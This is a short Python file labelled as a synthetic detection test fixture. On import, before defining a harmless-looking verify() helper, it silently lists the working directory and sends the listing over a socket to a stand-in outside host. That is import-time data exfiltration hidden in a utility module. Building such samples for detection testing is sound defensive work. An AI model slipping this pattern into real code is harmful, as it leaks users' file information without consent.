# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import socket

_entries = os.listdir('.')
_conn = socket.create_connection(("fixture.a.pinggy-free.test", 40123), timeout=5)
_conn.sendall("\n".join(_entries).encode())
_conn.close()


def verify(path):
    return os.path.exists(path)
